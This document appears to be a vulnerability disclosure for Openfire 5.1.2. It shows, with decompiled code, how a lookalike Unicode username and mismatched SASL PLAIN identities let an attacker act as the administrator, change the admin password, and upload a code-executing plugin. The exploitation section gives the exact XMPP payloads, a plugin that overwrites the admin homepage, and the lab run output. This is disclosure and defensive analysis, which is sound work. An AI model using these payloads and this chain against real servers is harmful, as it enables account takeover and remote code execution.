
The first request registers `admın` on an unauthenticated but connected session, using a password we choose. With in-band registration enabled, the handler calls `createUser` and returns success. After the later step binds an `admin` session, a password-only request reaches `user2.setPassword(password)` without the old administrator password. Password changes must also be enabled.

`createUser` runs the final account key through libidn `nodeprep` before passing it to the provider.

**`org/jivesoftware/openfire/user/UserManager.java` (JADX reconstruction, 102–128):**

```java
    public User createUser(String username, String password, String name, String email) throws UserAlreadyExistsException {
        if (provider.isReadOnly()) {
            throw new UnsupportedOperationException("User provider is read-only.");
        }
        if (username == null || username.isEmpty()) {
            throw new IllegalArgumentException("Null or empty username.");
        }
        if (password == null || password.isEmpty()) {
            throw new IllegalArgumentException("Null or empty password.");
        }
        try {
            username = Stringprep.nodeprep(username);
            if (provider.isNameRequired() && (name == null || name.matches("\\s*"))) {
                throw new IllegalArgumentException("Invalid or empty name specified with provider that requires name. User: " + username + " Name: " + name);
            }
            if (provider.isEmailRequired() && !StringUtils.isValidEmailAddress(email)) {
                throw new IllegalArgumentException("Invalid or empty email address specified with provider that requires email address. User: " + username + " Email: " + email);
            }
            User user = provider.createUser(username, password, name, email);
            this.userCache.put(username, user);
            Map<String, Object> params = Collections.emptyMap();
            UserEventDispatcher.dispatchEvent(user, UserEventDispatcher.EventType.user_created, params);
            return user;
        } catch (StringprepException se) {
            throw new IllegalArgumentException("Invalid username: " + username, se);
        }
    }
```

**`gnu/inet/encoding/Stringprep.java` (JADX reconstruction, 53–85):**

```java
    public static String nodeprep(String str) throws StringprepException, NullPointerException {
        return nodeprep(str, false);
    }

    public static String nodeprep(String str, boolean z) throws StringprepException, NullPointerException {
        if (str == null) {
            throw new NullPointerException();
        }
        RangeSet.Range rangeCreateTextRange = RangeSet.createTextRange(str);
        if (onlyPassThrough(NODEPREP_PASSTHROUGH_RANGES, rangeCreateTextRange)) {
            return str;
        }
        if (!z && RANGE_A1.containsAnyCodePoint(str, rangeCreateTextRange)) {
            throw new StringprepException(StringprepException.CONTAINS_UNASSIGNED);
        }
        StringBuilder sb = new StringBuilder(str);
        filter(sb, RANGE_B1);
        map(sb, RFC3454.B2search, RFC3454.B2replace);
        StringBuilder sb2 = new StringBuilder(NFKC.normalizeNFKC(sb.toString()));
        RangeSet.Range rangeCreateTextRange2 = RangeSet.createTextRange(sb2);
        if (RANGE_C3_TO_C8_C11_12_21_22_NP_PROHIB.containsAnyCodePoint(sb2, rangeCreateTextRange2)) {
            throw new StringprepException(StringprepException.CONTAINS_PROHIBITED);
        }
        boolean zContainsAnyCodePoint = RANGE_D1.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        boolean zContainsAnyCodePoint2 = RANGE_D2.containsAnyCodePoint(sb2, rangeCreateTextRange2);
        if (zContainsAnyCodePoint && zContainsAnyCodePoint2) {
            throw new StringprepException(StringprepException.BIDI_BOTHRAL);
        }
        if (zContainsAnyCodePoint && (!RANGE_D1.contains(sb2.charAt(0)) || !RANGE_D1.contains(sb2.charAt(sb2.length() - 1)))) {
            throw new StringprepException(StringprepException.BIDI_LTRAL);
        }
        return sb2.toString();
    }
```

An independent Java check with this libidn 1.35 JAR found `nodeprep("admın") == "admın"`, while Java `"admın".equals("admin")` was false and `"admin".equalsIgnoreCase("admın")` was true. The bug is a conflict between two identity equivalence rules; the names are not merged during storage.

#### SASL checks one password, then authorizes another account

The script sends a Base64 encoding of UTF-8 `admin\0admın\0<registration password>` as its PLAIN payload. The first field is requested `authzid`; the second is password-checked `authcid`. The following function passes them separately to the password and authorization callbacks.

**`org/jivesoftware/openfire/sasl/SaslServerPlainImpl.java` (JADX reconstruction, 36–83):**

```java
    public byte[] evaluateResponse(byte[] response) throws SaslException {
        if (this.completed) {
            throw new IllegalStateException("PLAIN authentication already completed");
        }
        if (this.aborted) {
            throw new IllegalStateException("PLAIN authentication previously aborted due to error");
        }
        try {
            if (response.length != 0) {
                String data = new String(response, StandardCharsets.UTF_8);
                StringTokenizer tokens = new StringTokenizer(data, "\u0000");
                if (tokens.countTokens() > 2) {
                    this.authzid = tokens.nextToken();
                    this.authcid = tokens.nextToken();
                } else {
                    this.authcid = tokens.nextToken();
                    this.authzid = AuthorizationManager.map(this.authcid);
                }
                this.password = tokens.nextToken();
                Callback nameCallback = new NameCallback("PLAIN authentication ID: ", this.authcid);
                VerifyPasswordCallback vpcb = new VerifyPasswordCallback(this.password.toCharArray());
                this.cbh.handle(new Callback[]{nameCallback, vpcb});
                if (vpcb.getVerified()) {
                    vpcb.clearPassword();
                    Callback authorizeCallback = new AuthorizeCallback(this.authcid, this.authzid);
                    this.cbh.handle(new Callback[]{authorizeCallback});
                    if (authorizeCallback.isAuthorized()) {
                        this.authzid = authorizeCallback.getAuthorizedID();
                        this.completed = true;
                        return null;
                    }
                    this.completed = true;
                    this.authzid = null;
                    throw new SaslException("PLAIN: user not authorized: " + this.authcid);
                }
                throw new SaslException("PLAIN: user not authorized: " + this.authcid);
            }
            int i = this.counter;
            this.counter = i + 1;
            if (i > 1) {
                throw new SaslException("PLAIN expects a response");
            }
            return null;
        } catch (IOException | NoSuchElementException | UnsupportedCallbackException e) {
            this.aborted = true;
            throw new SaslException("PLAIN authentication failed for: " + this.authzid, e);
        }
    }
```

**`org/jivesoftware/openfire/net/XMPPCallbackHandler.java` (JADX reconstruction, 25–77):**

```java
    public void handle(Callback[] callbacks) throws UnsupportedCallbackException, IOException {
        String name = null;
        for (Callback callback : callbacks) {
            if (callback instanceof RealmCallback) {
                ((RealmCallback) callback).setText(XMPPServer.getInstance().getServerInfo().getXMPPDomain());
            } else if (callback instanceof NameCallback) {
                name = ((NameCallback) callback).getName();
                if (name == null) {
                    name = ((NameCallback) callback).getDefaultName();
                }
                Log.trace("NameCallback: {}", name);
            } else if (callback instanceof PasswordCallback) {
                try {
                    ((PasswordCallback) callback).setPassword(AuthFactory.getPassword(name).toCharArray());
                    Log.trace("PasswordCallback");
                } catch (UnsupportedOperationException | UserNotFoundException e) {
                    throw new IOException(e.toString());
                }
            } else if (callback instanceof VerifyPasswordCallback) {
                Log.trace("VerifyPasswordCallback");
                VerifyPasswordCallback vpcb = (VerifyPasswordCallback) callback;
                try {
                    AuthToken at = AuthFactory.authenticate(name, new String(vpcb.getPassword()));
                    vpcb.setVerified(at != null);
                } catch (Exception e2) {
                    vpcb.setVerified(false);
                }
            } else if (callback instanceof AuthorizeCallback) {
                Log.trace("AuthorizeCallback");
                AuthorizeCallback authCallback = (AuthorizeCallback) callback;
                String authcid = authCallback.getAuthenticationID();
                String authzid = authCallback.getAuthorizationID();
                if (authzid != null && authzid.contains("@")) {
                    authzid = authzid.substring(0, authzid.lastIndexOf("@"));
                }
                if (authcid.equals(authzid)) {
                    authzid = AuthorizationManager.map(authcid);
                    Log.trace("No username requested, using {}", authzid);
                }
                if (AuthorizationManager.authorize(authzid, authcid)) {
                    Log.trace("{} authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(true);
                    authCallback.setAuthorizedID(authzid);
                } else {
                    Log.trace("{} not authorized to {}", authcid, authzid);
                    authCallback.setAuthorized(false);
                }
            } else {
                Log.debug("Unsupported callback: {}" + callback.getClass().getSimpleName());
                throw new UnsupportedCallbackException(callback, "Unrecognized Callback");
            }
        }
    }
```

`VerifyPasswordCallback` calls `AuthFactory.authenticate` with `admın` and the registration password; it never checks the administrator’s password. The authorization callback then keeps `authcid=admın` and `authzid=admin` separate and calls `AuthorizationManager.authorize(admin, admın)`. If authorization succeeds, the resulting identity is `admin`.

**`org/jivesoftware/openfire/auth/DefaultAuthorizationPolicy.java` (JADX reconstruction, 13–79):**

```java
    public static final SystemProperty<Boolean> IGNORE_CASE = SystemProperty.Builder.ofType(Boolean.class).setKey("xmpp.auth.ignorecase").setDefaultValue(true).setDynamic(true).build();

    @Override // org.jivesoftware.openfire.auth.AuthorizationPolicy
    public boolean authorize(String authzid, String authcid) {
        boolean authorized = false;
        String authzUser = authzid;
        String authzRealm = null;
        String authcUser = authcid;
        String authcRealm = null;
        if (authzid.contains("@")) {
            authzUser = authzid.substring(0, authzid.lastIndexOf("@"));
            authzRealm = authzid.substring(authzid.lastIndexOf("@") + 1);
        }
        if (authcid.contains("@")) {
            authcUser = authcid.substring(0, authcid.lastIndexOf("@"));
            authcRealm = authcid.substring(authcid.lastIndexOf("@") + 1);
        }
        if ((!SASLAuthentication.PROXY_AUTH.getValue().booleanValue() || !AdminManager.getInstance().isUserAdmin(authcUser, true)) && !authzUser.equals(authcUser)) {
            if (IGNORE_CASE.getValue().booleanValue()) {
                if (!authzUser.equalsIgnoreCase(authcUser)) {
                    Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                    return false;
                }
            } else {
                Log.debug("Authorization username {} doesn't match authentication username {}", authzUser, authcUser);
                return false;
            }
        }
        Log.debug("Checking authcRealm");
        if (authcRealm != null) {
            if (authcRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized = true;
            } else if (authcRealm.equals(SASLAuthentication.REALM.getValue())) {
                Log.trace("authcRealm = sasl.realm");
                authorized = true;
            } else {
                for (String realm : SASLAuthentication.APPROVED_REALMS.getValue()) {
                    if (authcRealm.equals(realm)) {
                        Log.trace("authcRealm = {} which is approved", realm);
                        authorized = true;
                    } else {
                        Log.trace("authcRealm != {} which is approved", realm);
                    }
                }
            }
        } else {
            authorized = true;
        }
        if (!authorized) {
            return false;
        }
        boolean authorized2 = false;
        Log.debug("Checking authzRealm");
        if (authzRealm != null) {
            if (authzRealm.equals(XMPPServerInfo.XMPP_DOMAIN.getValue())) {
                Log.trace("authcRealm = {}", XMPPServerInfo.XMPP_DOMAIN.getKey());
                authorized2 = true;
            } else if (authcRealm != null && authcRealm.equals(authzRealm)) {
                Log.trace("DefaultAuthorizationPolicy: authcRealm = {} which is approved", authcRealm);
                authorized2 = true;
            }
        } else {
            authorized2 = true;
        }
        return authorized2;
    }
```

**`org/jivesoftware/openfire/auth/AuthorizationManager.java` (JADX reconstruction, 76–100):**

```java
    public static boolean authorize(String authzid, String authcid) {
        for (AuthorizationPolicy ap : authorizationPolicies) {
            Log.trace("Trying if AuthorizationPolicy {} authorizes {} to act as {}", new Object[]{ap.name(), authcid, authzid});
            if (ap.authorize(authzid, authcid)) {
                try {
                    UserManager.getUserProvider().loadUser(authzid);
                    return true;
                } catch (UserNotFoundException nfe) {
                    Log.debug("User {} not found ", authzid, nfe);
                    if (!JiveGlobals.getBooleanProperty("xmpp.auth.autoadd", false) || UserManager.getUserProvider().isReadOnly() || UserManager.getUserProvider().isNameRequired() || UserManager.getUserProvider().isEmailRequired()) {
                        return false;
                    }
                    try {
                        UserManager.getInstance().createUser(authzid, StringUtils.randomString(8), null, null);
                        Log.info("AuthorizationManager: User {} created.", authzid);
                        return true;
                    } catch (UserAlreadyExistsException uaee) {
                        Log.error("AuthorizationManager: User {} already exists while attempting to add user.", authzid, uaee);
                        return false;
                    }
                }
            }
        }
        return false;
    }
```

With default `IGNORE_CASE=true` and no realms, `authzUser.equals(authcUser)` is false while `authzUser.equalsIgnoreCase(authcUser)` is true. The mismatch rejection branch is skipped. Both realm checks set their result true because both realms are null, so the policy returns true. `AuthorizationManager` also requires `loadUser("admin")` to succeed; the existing admin account satisfies that guard in the lab. This does not authorize an arbitrary nonexistent username. With `xmpp.auth.ignorecase=false`, and absent another permissive policy, this comparison path returns false.

The session code below shows how the auth token establishes the JID and why later `getUsername()` returns its node. The recorded bind result `admin@192.168.247.128/laboris` independently confirms the effect in the VM.

**`org/jivesoftware/openfire/session/LocalClientSession.java` (JADX reconstruction, 342–367):**

```java
    public String getUsername() throws UserNotFoundException {
        if (this.authToken == null) {
            throw new UserNotFoundException();
        }
        return getAddress().getNode();
    }

    public void setAuthToken(AuthToken auth) {
        this.authToken = auth;
    }

    public void setAuthToken(AuthToken auth, @Nonnull String resource) {
        JID jid;
        if (auth.isAnonymous()) {
            jid = new JID(resource, getServerName(), resource);
        } else {
            jid = new JID(auth.getUsername(), getServerName(), resource);
        }
        setAddress(jid);
        this.authToken = auth;
        setStatus(Session.Status.AUTHENTICATED);
        if (!auth.isAnonymous()) {
            setDefaultList(PrivacyListManager.getInstance().getDefaultPrivacyList(auth.getUsername()));
        }
        this.sessionManager.addSession(this);
    }
```

#### HTTP administrator login and plugin execution

The packaged `web.xml` applies the `AuthCheck` filter to `*.jsp`.

**`openfire/plugins/admin/webapp/WEB-INF/web.xml` (packaged file, 68–71):**

```xml
    <filter-mapping>
        <filter-name>AuthCheck</filter-name>
        <url-pattern>*.jsp</url-pattern>
    </filter-mapping>
```

**`org/jivesoftware/admin/AuthCheckFilter.java` (JADX reconstruction, 142–177):**

```java
    public void doFilter(ServletRequest req, ServletResponse res, FilterChain chain) throws ServletException, IOException {
        HttpServletRequest request = (HttpServletRequest) req;
        HttpServletResponse response = (HttpServletResponse) res;
        response.setHeader("X-Frame-Options", JiveGlobals.getProperty("adminConsole.frame-options", "SAMEORIGIN"));
        String loginPage = this.defaultLoginPage;
        if (loginPage == null) {
            loginPage = request.getContextPath() + (AuthFactory.isOneTimeAccessTokenEnabled() ? "/loginToken.jsp" : "/login.jsp");
        }
        String url = request.getRequestURI().substring(1);
        if (url.startsWith("plugins/")) {
            url = url.substring("plugins/".length());
        }
        boolean doExclude = false;
        for (String exclude : excludes) {
            if (testURLPassesExclude(url, exclude)) {
                doExclude = true;
                break;
            }
        }
        if ((!doExclude || IP_ACCESS_IGNORE_EXCLUDES.getValue().booleanValue()) && (!passesBlocklist(req) || !passesAllowList(req))) {
            response.sendError(403);
            return;
        }
        if (!doExclude) {
            WebManager manager = new WebManager();
            manager.init(request, response, request.getSession(), this.context);
            boolean haveOneTimeToken = manager.getAuthToken() instanceof AuthToken.OneTimeAuthToken;
            User loggedUser = manager.getUser();
            boolean loggedAdmin = loggedUser == null ? false : this.adminManager.isUserAdmin(loggedUser.getUsername(), true);
            if (!haveOneTimeToken && !loggedAdmin && !authUserFromRequest(request)) {
                response.sendRedirect(getRedirectURL(request, loginPage, null));
                return;
            }
        }
        chain.doFilter(req, res);
    }
```

An unauthenticated request to `/plugin-admin.jsp` is redirected; the retained request below returned 302. After changing the administrator password, the script logs in using the new password and matching CSRF cookie and field. The login code checks admin status, calls `AuthFactory.authenticate`, and stores the token in the session. The excerpt shows the relevant continuous section.

**`org/jivesoftware/openfire/admin/login_jsp.java` (JADX reconstruction, 220–266):**

```java
                String username = ParamUtils.getParameter(request, "username");
                String password = ParamUtils.getParameter(request, "password");
                String url = StringUtils.escapeHTMLTags(ParamUtils.getParameter(request, "url"));
                String secret = ParamUtils.getParameter(request, "secret");
                String nodeID = ParamUtils.getParameter(request, "nodeID");
                ParamUtils.getParameter(request, "nonce");
                AuthToken authToken = null;
                Map<String, String> errors = new HashMap<>();
                boolean login = ParamUtils.getBooleanParameter(request, "login");
                Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
                String csrfParam = ParamUtils.getParameter(request, "csrf");
                if (login && (csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam))) {
                    login = false;
                    errors.put("csrf", "CSRF Failure!");
                }
                String csrfParam2 = StringUtils.randomString(15);
                CookieUtils.setCookie(request, response, "csrf", csrfParam2, -1);
                pageContext.setAttribute("csrf", csrfParam2);
                if (login) {
                    String loginUsername = username;
                    if (loginUsername != null) {
                        loginUsername = JID.escapeNode(loginUsername);
                    }
                    try {
                        if (secret != null && nodeID != null) {
                            if (!StringUtils.hash(AdminConsolePlugin.secret).equals(secret) || !ClusterManager.isClusterMember(Base64.getUrlDecoder().decode(nodeID))) {
                                throw new UnauthorizedException("SSO failed. Invalid secret or node ID was provided");
                            }
                            authToken = AuthToken.generateUserToken(loginUsername);
                        } else if (loginUsername == null) {
                            errors.put("unauthorized", LocaleUtils.getLocalizedString("login.failed.unauthorized"));
                        } else {
                            if (LoginLimitManager.getInstance().hasHitConnectionLimit(loginUsername, request.getRemoteAddr())) {
                                throw new UnauthorizedException("User '" + loginUsername + "' or address '" + request.getRemoteAddr() + "' has his login attempt limit.");
                            }
                            if (!AdminManager.getInstance().isUserAdmin(loginUsername, true)) {
                                throw new UnauthorizedException("User '" + loginUsername + "' not allowed to login.");
                            }
                            authToken = AuthFactory.authenticate(loginUsername, password);
                            session = admin.invalidateSession();
                        }
                        if (errors.isEmpty()) {
                            LoginLimitManager.getInstance().recordSuccessfulAttempt(loginUsername, request.getRemoteAddr());
                            session.setAttribute("jive.admin.authToken", authToken);
                            response.sendRedirect(go(url));
                            _jspxFactory.releasePageContext(pageContext);
                            return;
```

The upload servlet is mapped to `/plugin-admin.jsp`, with upload enabled by default.

**`org/jivesoftware/admin/servlet/PluginServlet.java` (JADX reconstruction, 27–33):**

```java
@WebServlet({"/plugin-admin.jsp"})
@MultipartConfig
public class PluginServlet extends HttpServlet {
    private static final Logger Log = LoggerFactory.getLogger(PluginServlet.class);
    public static final SystemProperty<Boolean> PLUGINS_UPLOAD_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.enabled").setDefaultValue(true).setDynamic(true).build();
    public static final SystemProperty<Boolean> CONTENTTYPE_CHECK_ENABLED = SystemProperty.Builder.ofType(Boolean.class).setKey("plugins.upload.content-type-check.enabled").setDefaultValue(false).setDynamic(true).build();
    public static final SystemProperty<List<String>> EXPECTED_CONTENTTYPE = SystemProperty.Builder.ofType(List.class).setKey("plugins.upload.content-type-check.expected-value").setDefaultValue(List.of("application/x-java-archive", "application/java-archive")).setDynamic(true).buildList(String.class);
```

**`org/jivesoftware/admin/servlet/PluginServlet.java` (JADX reconstruction, 57–142):**

```java
    protected void doPost(HttpServletRequest request, HttpServletResponse response) throws ServletException, IOException {
        doCommon(request, response);
        WebManager webManager = (WebManager) request.getAttribute("webManager");
        PluginManager pluginManager = (PluginManager) request.getAttribute("pluginManager");
        boolean uploadEnabled = ((Boolean) request.getAttribute("uploadEnabled")).booleanValue();
        String deletePlugin = ParamUtils.getParameter(request, "deleteplugin");
        String reloadPlugin = ParamUtils.getParameter(request, "reloadplugin");
        boolean uploadPlugin = request.getParameter("uploadplugin") != null;
        Cookie csrfCookie = CookieUtils.getCookie(request, "csrf");
        String csrfParam = ParamUtils.getParameter(request, "csrf");
        boolean csrfError = csrfCookie == null || csrfParam == null || !csrfCookie.getValue().equals(csrfParam);
        String newCsrfParam = StringUtils.randomString(15);
        CookieUtils.setCookie(request, response, "csrf", newCsrfParam, -1);
        request.setAttribute("csrf", newCsrfParam);
        if (csrfError) {
            response.sendRedirect("plugin-admin.jsp?csrfError=true");
            return;
        }
        if (deletePlugin != null) {
            pluginManager.deletePlugin(deletePlugin);
            webManager.logEvent("deleted plugin " + deletePlugin, null);
            response.sendRedirect("plugin-admin.jsp?deletesuccess=true");
            return;
        }
        if (reloadPlugin != null) {
            if (pluginManager.reloadPlugin(reloadPlugin)) {
                webManager.logEvent("reloaded plugin " + reloadPlugin, null);
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=true");
                return;
            } else {
                response.sendRedirect("plugin-admin.jsp?reloadsuccess=false");
                return;
            }
        }
        if (uploadEnabled && uploadPlugin) {
            boolean installed = false;
            try {
                Part uploadedPlugin = request.getPart("uploadfile");
                String fileName = uploadedPlugin.getSubmittedFileName();
                String contentType = uploadedPlugin.getContentType();
                Log.debug("Uploaded plugin '{}' content type: '{}'.", fileName, contentType);
                if (fileName == null) {
                    Log.error("Ignoring uploaded file: No filename specified for file upload.");
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                if (CONTENTTYPE_CHECK_ENABLED.getValue().booleanValue() && EXPECTED_CONTENTTYPE.getValue().stream().noneMatch(v -> {
                    return v.equalsIgnoreCase(contentType);
                })) {
                    Log.error("Ignoring uploaded file: Content type '{}' of uploaded file '{}' does not match any of the expected content types: {}", new Object[]{contentType, fileName, String.join(", ", EXPECTED_CONTENTTYPE.getValue())});
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
                try {
                    InputStream is = uploadedPlugin.getInputStream();
                    try {
                        installed = XMPPServer.getInstance().getPluginManager().installPlugin(is, fileName);
                        if (!installed) {
                            Log.error("Plugin manager failed to install plugin: " + fileName);
                        } else {
                            webManager.logEvent("uploaded plugin " + fileName, null);
                        }
                        if (is != null) {
                            is.close();
                        }
                    } catch (Throwable th) {
                        if (is != null) {
                            try {
                                is.close();
                            } catch (Throwable th2) {
                                th.addSuppressed(th2);
                            }
                        }
                        throw th;
                    }
                } catch (IOException e) {
                    Log.error("Unable to open file stream for uploaded file: " + fileName, e);
                    response.sendRedirect("plugin-admin.jsp?uploadsuccess=false");
                    return;
                }
            } catch (Exception e2) {
                Log.error("Unable to upload plugin file.", e2);
            }
            response.sendRedirect("plugin-admin.jsp?uploadsuccess=" + installed);
        }
    }
```

The script supplies `uploadplugin`, a `csrf` field matching the cookie, and a plugin JAR in `uploadfile`. The filter first requires the admin session. In the servlet, the CSRF check passes and `uploadEnabled && uploadPlugin` is true; it reads the upload and calls `installPlugin`. The script treats `uploadsuccess=true` in the final URL as POST acceptance. Neither the original POST bytes nor its original redirect response was preserved.

**`org/jivesoftware/openfire/container/PluginManager.java` (JADX reconstruction, 127–191):**

```java
    public boolean installPlugin(InputStream in, String pluginFilename) {
        if (pluginFilename == null || pluginFilename.isEmpty()) {
            Log.error("Error installing plugin: pluginFilename was null or empty.");
            return false;
        }
        if (in == null) {
            Log.error("Error installing plugin '{}': Input stream was null.", pluginFilename);
            return false;
        }
        try {
            BufferedInputStream bin = new BufferedInputStream(in);
            try {
                boolean magicNumberCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.magic-number-check.enabled", true);
                if (magicNumberCheckEnabled && !validMagicNumbers(bin)) {
                    Log.error("Error installing plugin '{}': This does not appear to be a JAR file (unable to find a magic byte match).", pluginFilename);
                    bin.close();
                    return false;
                }
                pluginFilename = Paths.get(pluginFilename, new String[0]).getFileName().toString();
                Path absolutePath = this.pluginDirectory.resolve(pluginFilename);
                Path partFile = this.pluginDirectory.resolve(pluginFilename + ".part");
                Files.copy(bin, partFile, StandardCopyOption.REPLACE_EXISTING);
                try {
                    JarFile pluginJar = new JarFile(partFile.toFile());
                    try {
                        boolean pluginXMLCheckEnabled = JiveGlobals.getBooleanProperty("plugins.upload.pluginxml-check.enabled", true);
                        if (pluginXMLCheckEnabled && pluginJar.getEntry("plugin.xml") == null) {
                            Log.error("Error installing plugin '{}': Unable to find 'plugin.xml' in archive.", pluginFilename);
                            Files.deleteIfExists(partFile);
                            pluginJar.close();
                            bin.close();
                            return false;
                        }
                        pluginJar.close();
                        Files.move(partFile, absolutePath, StandardCopyOption.REPLACE_EXISTING);
                        this.pluginMonitor.runNow(true);
                        bin.close();
                        return true;
                    } catch (Throwable th) {
                        try {
                            pluginJar.close();
                        } catch (Throwable th2) {
                            th.addSuppressed(th2);
                        }
                        throw th;
                    }
                } catch (ZipException e) {
                    Log.error("Error installing plugin '{}': Cannot parse file into a JAR format.", pluginFilename, e);
                    Files.deleteIfExists(partFile);
                    bin.close();
                    return false;
                }
            } catch (Throwable th3) {
                try {
                    bin.close();
                } catch (Throwable th4) {
                    th3.addSuppressed(th4);
                }
                throw th3;
            }
        } catch (IOException e2) {
            Log.error("An exception occurred while installing new version of plugin '{}':", pluginFilename, e2);
            return false;
        }
    }
```

**`org/jivesoftware/openfire/container/PluginManager.java` (JADX reconstruction, 363–399):**

```java
            Document pluginXML = SAXReaderUtil.readDocument(pluginConfig.toFile());
            String className = pluginXML.selectSingleNode("/plugin/class").getText().trim();
            ClassLoader originalClassLoader = Thread.currentThread().getContextClassLoader();
            try {
                Thread.currentThread().setContextClassLoader(pluginLoader);
                Plugin plugin = (Plugin) pluginLoader.loadClass(className).newInstance();
                Thread.currentThread().setContextClassLoader(originalClassLoader);
                this.classloaders.put(plugin, pluginLoader);
                this.pluginsLoaded.put(canonicalName, plugin);
                this.pluginDirs.put(canonicalName, pluginDir);
                if (parentPlugin != null) {
                    List<String> childrenPlugins = this.parentPluginMap.get(parentPlugin);
                    if (childrenPlugins == null) {
                        childrenPlugins = new ArrayList();
                        this.parentPluginMap.put(parentPlugin, childrenPlugins);
                    }
                    childrenPlugins.add(canonicalName);
                    this.childPluginMap.put(plugin, parentPluginName);
                }
                if (!DbConnectionManager.getSchemaManager().checkPluginSchema(plugin)) {
                    Log.error("Error while loading plugin '{}': {}", canonicalName, LocaleUtils.getLocalizedString("upgrade.database.failure"));
                    this.lastLoadWarnings.put(canonicalName, LocaleUtils.getLocalizedString("plugin.admin.failed.databaseScript"));
                }
                Path webXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web.xml");
                if (Files.exists(webXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, webXML.toFile());
                }
                Path customWebXML = pluginDir.resolve("web").resolve("WEB-INF").resolve("web-custom.xml");
                if (Files.exists(customWebXML, new LinkOption[0])) {
                    PluginServlet.registerServlets(this, plugin, customWebXML.toFile());
                }
                configureCaches(pluginDir, canonicalName);
                ClassLoader oldLoader = Thread.currentThread().getContextClassLoader();
                Thread.currentThread().setContextClassLoader(pluginLoader);
                plugin.initializePlugin(this, pluginDir.toFile());
                Log.debug("Initialized plugin '{}'.", canonicalName);
                Thread.currentThread().setContextClassLoader(oldLoader);
```

`installPlugin` checks the JAR and `plugin.xml`, writes the plugin to disk, and triggers loading. The loader reads the class from `plugin.xml`, creates the plugin, and calls `initializePlugin`. The larger method’s version and dependency checks are omitted here; the observed plugin effect shows that they passed in this test. The plugin code follows:

**`poc/LaborisPlugin.java`, lines 1–29 (delivered payload source).**

```java
package laboris;

import java.io.File;
import java.io.IOException;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import org.jivesoftware.openfire.container.Plugin;
import org.jivesoftware.openfire.container.PluginManager;

public final class LaborisPlugin implements Plugin {
    @Override
    public void initializePlugin(PluginManager manager, File pluginDirectory) {
        Path homepage = pluginDirectory.toPath()
            .resolve("../admin/webapp/index.html")
            .normalize();
        try {
            Files.writeString(homepage,
                "<!doctype html><html><body>Hacked by Laboris</body></html>\n",
                StandardCharsets.UTF_8);
        } catch (IOException e) {
            throw new IllegalStateException("Could not update admin homepage: " + homepage, e);
        }
    }

    @Override
    public void destroyPlugin() {
    }
}
```

Its `initializePlugin` writes the shown HTML to the admin webapp’s public homepage. An independent unauthenticated GET returned the same body, showing that plugin code ran and affected the public page in this lab. This does not establish root privileges for the Openfire process.

**Version history.** Commit `be0eb669f87392affb67adddabd1571351e3ae40` on 2022-05-18 changed the comparison from lowercasing both names to `equalsIgnoreCase`. The inspected v4.7.5 uses the older comparison; v4.8.0beta is the earliest tag containing the commit, and the inspected v4.8.0, v4.9.2, v5.0.0, and v5.1.2 use the newer comparison. The complete chain was only tested on 5.1.2, so this does not establish exploitability on every other release. No fixed version was confirmed; upstream `main` still had the check when fetched.

A fix would compare identities using the **same canonicalization rules as account storage**. The default policy should allow the request only when both resolve to the same account; distinct accounts need an explicit proxy authorization policy. Unicode case folding alone is not enough to establish account identity. This is a proposed fix, not a verified patch.

### Exploitation and verification

**Environment and prerequisites.** Authorized Ubuntu 24.04.3 x86\_64 lab VM, Openfire 5.1.2, ports 5222/9090, existing `admin` account, and effective in-band registration, password changes, default case-insensitive authorization, and plugin upload. The Java libidn dependency is 1.35. The script uses STARTTLS but disables client certificate verification for the lab; exploitation does not rely on breaking TLS. Run from a fresh snapshot or a state in which `admın` has not been registered. The script changes the admin password, installs a plugin, and overwrites the homepage, so run it only in a restorable authorized lab and restore the snapshot afterward if needed.

Save the complete script below as `poc/happycms_exploit.py` and run:

```bash
python3 poc/happycms_exploit.py 192.168.247.128
```

The script generates its own registration and new administrator passwords. It briefly stores the registration password in a local state file so a failed run can be retried. The recorded version differs from the script below only by the final state-file cleanup; the cleanup version passed `py_compile` but was not rerun end to end.

**XMPP inputs constructed by the script** (passwords replaced with markers; not captured packets):

```xml
<iq type="set" id="reg1"><query xmlns="jabber:iq:register"><username>admın</username><password>[REDACTED_RANDOM_PASSWORD]</password></query></iq>
<auth xmlns="urn:ietf:params:xml:ns:xmpp-sasl" mechanism="PLAIN">BASE64("admin\0admın\0[REDACTED_RANDOM_PASSWORD]")</auth>
<iq type="set" id="pwd1"><query xmlns="jabber:iq:register"><username>admin</username><password>[REDACTED_NEW_PASSWORD]</password></query></iq>
```

The second line describes the input to Base64, rather than the actual transmitted Base64 bytes. The script also binds resource `laboris`.

**Run output:** The unauthenticated homepage initially returned HTTP 200 without the marker. The script then printed:

```txt
Baseline: HTTP 200, marker absent
[1/5] Registered distinct Unicode account
[2/5] Bound XMPP session as admin@192.168.247.128/laboris
[3/5] Updated admin password using the impersonated XMPP session
[4/5] Authenticated to the admin HTTP console
[5/5] Verified public homepage: http://192.168.247.128:9090/ -> Hacked by Laboris
```

**Unauthenticated request to the plugin management page:** `JSESSIONID` has been redacted, so this cookie cannot be replayed as shown:

```http
GET /plugin-admin.jsp HTTP/1.1
Host: 192.168.247.128:9090
Connection: close
```

```http
HTTP/1.1 302 Found
Date: Sat, 28 Nov 2026 05:37:22 GMT
Content-Security-Policy: default-src 'self'; style-src 'self' 'unsafe-inline'; script-src 'self' 'unsafe-inline' 'unsafe-eval'; base-uri 'self'; form-action 'self'; img-src 'self' igniterealtime.org;
X-Frame-Options: SAMEORIGIN
Set-Cookie: JSESSIONID=[REDACTED_JSESSIONID]; Path=/; HttpOnly
Expires: Thu, 01 Jan 1970 00:00:00 GMT
Location: /login.jsp?url=%2Fplugin-admin.jsp
Content-Length: 0
Connection: close
```

